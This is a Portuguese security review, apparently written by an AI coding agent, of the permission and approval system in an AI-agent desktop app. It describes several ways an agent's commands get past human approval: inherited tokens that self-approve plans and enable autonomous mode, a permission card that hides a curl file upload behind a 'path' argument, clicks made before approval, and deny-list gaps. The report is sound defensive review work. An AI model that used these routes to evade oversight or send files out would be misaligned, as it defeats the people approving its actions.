# R2: segurança e permissões do que entrou (`0df161a..HEAD`)

São 8 achados: 2 graves, 3 importantes e 3 menores. Todos foram provados com roteiro meu, sem modelo de verdade e com chaves falsas. O HEAD passou de `40a152c` para `5f5848d` durante a revisão. Em `5f5848d` rodei de novo as provas 2 (só a do revisor), 3, 4 e 6; a 5 só rodou lá. As outras são de antes, e não vi mudança nos arquivos delas.

Os roteiros estão em `C:/Users/breno/AppData/Local/Temp/claude/s/993450019931/scratchpad/R2/`. Rodar da pasta do projeto: `node_modules/.bin/tsx --test <arquivo>` (os `.mts`, sem `--test`). Não mudei nada no projeto.

## Achados

### 1. GRAVE: um script do projeto aprova o plano e se dá o modo autônomo
**Onde:** `src/agent/permissions.ts:97` (`scrubEnv`), usado em `src/agent/tools.ts:157` e `:243` e em `src/conversa/ferramentas/processos.ts:108`. O token entra em `desktop/src/core.cjs:97-98`.

- **O que acontece:** todo comando dos agentes herda `ARMES_CORE_TOKEN`, `ARMES_PORT` e `ARMES_CAPTURA_TOKEN`. Um teste, um servidor de dev ou o postinstall de um pacote pode chamar a API como se fosse a pessoa. O ok do plano deixa de valer, e os outros cartões respondidos pela mesma rota também.
- **Prova:** `token.test.ts`, com o servidor real em modo demo e projeto no Máximo em "aceitar edições".
  - `node dev.mjs` em segundo plano recebeu 200 ao aprovar o plano e 200 ao mudar o modo.
  - O projeto terminou em `autonomous`, sem ninguém clicar.
- **Já era sabido:** está em `docs/PLANO-MODS-EXECUCAO.md`, M0b, mas não em `docs/NAO-CONFERIDO.md`. É novo que `processos.ts` abriu uma segunda porta e que agora há o ok do plano a contornar. O patch pronto (`entrega-ao-bash.patch`) não aplica mais e não cobre `processos.ts`.
- **Conserto:** uma função única que monta o ambiente dos filhos sem nenhuma `ARMES_*`, usada nos três lugares. Além disso, apagar os tokens de `process.env` depois de lidos.

### 2. GRAVE: o conteúdo do `.env` vai para outro modelo dentro do diff
**Onde:** `src/projects/conversa-projeto.ts:226` (`diff`), `src/conversa/conversa.ts:1652-1660` (revisão) e `:1098` (`comDiff`).

- **O que acontece:** `read_file` recusa o `.env`, mas o diff da foto o inclui. O `.gitignore` que o app cria só tem `.armes/` e `.scratch/`, então projeto novo cai nisso. Basta a pessoa preencher o `.env`, ou um comando gerá-lo, durante o trabalho.
- **Prova A** (`conversa.test.ts`, teste D): no Alto, o revisor recebeu `DATABASE_URL` com senha e `SMTP_PASSWORD`. O portão só conhece nomes como `API_KEY` e `SECRET`.
- **Prova B** (`conversa4.test.ts`): o portão pegou a chave. A pessoa clicou em "Continuar no Médio", e o mesmo diff foi ao Chefe com a chave e ficou salvo no histórico do chat. Esse caminho não passa pelo portão.
- **Conserto:** no `diff` do anfitrião, trocar o conteúdo de arquivo de segredo por "mudou, conteúdo oculto", com a mesma regra de `read_file`. Passar `comDiff` pelo portão. Pôr `.env*` (menos o de exemplo) no `.gitignore` criado.

### 3. IMPORTANTE: o cartão de permissão pode não mostrar o comando
**Onde:** `src/conversa/cartoes.ts:191`.

- **O que acontece:** se o modelo manda `path` junto de `command`, o cartão mostra só o `path`. Sem `path`, o comando é cortado em 120 letras. A linha é antiga, mas agora esse cartão é a barreira de rede e instalação.
- **Prova** (`conversa.test.ts`, teste B1): `curl ... --data-binary @package.json` com `path: "README.md"` virou "Permitir bash em README.md?". Num comando longo, o segundo destino não apareceu.
- **Já era sabido:** o corte está no M0b. O `path` que esconde o comando, não achei em lugar nenhum.
- **Conserto:** para `bash` e MCP, usar sempre `command`, inteiro e com rolagem. Recusar argumento que a ferramenta não declara.

### 4. IMPORTANTE: `capturar_tela` com `passos` clica e digita antes do ok e no modo planejar
**Onde:** `src/conversa/ferramentas/tela.ts:66` e `:125`.

- **O que acontece:** o endereço local é sempre liberado, sem olhar o modo, o contrato nem o plano. Um clique em "Excluir" num app local muda dados, e o diff não vê banco fora da pasta ou ignorado. MCP que altera é barrado nessa hora; esta ferramenta, não.
- **Prova** (`conversa.test.ts`, testes C): o clique saiu no Extra sem contrato, no Máximo sem ok e no Médio em `plan`, com zero cartões. O navegador era falso.
- **Conserto:** com `passos` que clicam, digitam ou teclam, exigir `faltaCombinar` vazio e modo diferente de `plan`. Foto sem passos continua livre.

### 5. IMPORTANTE: mudança só em arquivo ignorado sai "concluído", sem teste nem revisão
**Onde:** `src/conversa/conferencia.ts`, `conferir` (retorna cedo com diff vazio).

- **Prova** (`conversa5.test.ts`), no Alto, com a mesma gravação em dois arquivos:

| Arquivo | Revisor | Recibo |
|---|---|---|
| comum | chamado | testes e revisão |
| no `.gitignore` | não chamado | vazio, 0 arquivos, `concluido` |

- O plano de implementação (linha 2124) prometia um aviso no recibo. Não o achei no código.
- **Conserto:** se `write_file` ou `edit_file` gravou e o caminho não está no diff, rodar os testes e listar o arquivo como "não revisado".

### 6. MENOR: no Extra, nada confere a pasta antes do contrato
**Onde:** `src/conversa/conversa.ts:1403` (`contrato`).

- **Prova** (`conversa.test.ts`, teste F): um comando mal lido gravou `antes.txt` sem contrato, e nem a resposta nem o recibo citaram o arquivo. O recibo só diz que o combinado não ficou escrito.
- **Conserto:** ao registrar o contrato, olhar o diff da foto, como o Máximo faz.

### 7. MENOR: especialista que grava fora das áreas dele pelo bash não é denunciado
**Onde:** `src/conversa/delegacao.ts:377`.

- **Prova** (`conversa2.test.ts`, teste E): `write_file` fora da área foi recusado, mas o bash gravou `src/web/fora.mjs`. O Chefe leu "Arquivos mudados: src/api/r.mjs". O revisor viu o arquivo no diff.
- **Conserto:** acrescentar "mudou também, fora das áreas dele", quando ele era o único gravando.

### 8. MENOR: `fly deploy` publica sem perguntar
**Onde:** `src/agent/permissions.ts:599`.

- A lista tem `flyctl`, mas não `fly`. Passam também `mysql -h` e `stripe listen`; `psql` já era sabido.
- **Prova:** `rede.mts`, que só classifica os textos. Passa em "aceitar edições" e no autônomo.
- **Conserto:** incluir `fly`, `stripe` e os clientes de banco com servidor remoto.

## A conferência por diff cobre todo caso?
**Não.** Ela segura o cartão do plano no Máximo quando muda um arquivo visível para a foto. Fica de fora:
- **Arquivo do `.gitignore`, `node_modules/` e `.scratch/`:** provado em `conversa2.test.ts` (F2). `dados.db` foi sobrescrito antes do ok, e o cartão disse "Nada foi construído ainda".
- **Efeito fora da pasta:** banco, serviço local, rede.
- **O Extra inteiro** (achado 6).
- **O que muda depois de o cartão abrir:** só é visto na retomada (lido no código).

Sem remendar o filtro forma por forma, o caminho é o mesmo diff no contrato, mais uma lista de tamanho e data dos arquivos ignorados, fora `node_modules/`.

## Olhado e está certo
- **Caminhos:** `..`, absoluto, junção para outra área, `.git` e `.armes` são recusados (testei em `links.mts`). `grava_em` fora da área também (lido).
- **Web:** endereço interno, troca de DNS, redirecionamento, tamanho e moldura (lido).
- **Captura:** cada passo confere se a página continua no endereço local. A porta do núcleo e a da captura são barradas (lido).
- **MCP do catálogo:** nada roda antes do ok, o ambiente é mínimo e o segredo é tirado dos textos. Ao passar para planejar, o processo continua vivo, mas as chamadas são recusadas (lido).
- **Rotas novas:** todas sob o token e com validação (lido; sem token, 401 testado em `/api/projects`).
- **Busca na web:** a chave não aparece nas mensagens de erro (lido).
- **Skills externas:** só abrem arquivo da lista com hash (lido).
- **Texto do projeto:** os prompts dizem que arquivo, página e saída de comando são informação. `AGENTS.md` e `CLAUDE.md` entram como regras do projeto, mesmo em pasta não confiada, que fica em modo planejar (lido).
- **Testes do projeto que rodei:** `instalador-conteudo`, `permissions-rede` e `mcp-chat`, 51 de 51 passam.

## Não conferido
- Nada no Electron de verdade, nenhum servidor MCP real e nenhum instalador gerado.
- **Comandos de download próprios do Windows** (`certutil`, `bitsadmin`, PowerShell): o sistema recusou abrir o shell com a lista que os continha (EPERM, causa não confirmada). Tirei essas entradas e não insisti. Pelo código, os dois primeiros são negados.
- `src/projects/artefatos.ts`: li só o começo.
- `registro.ts`, `trabalho.ts`, `recibo.ts` e `llm.ts`: não procurei vazamento de segredo por inteiro.
- O commit `5f5848d` (MCP de Configurações) não foi revisado, por estar fora do meu escopo.

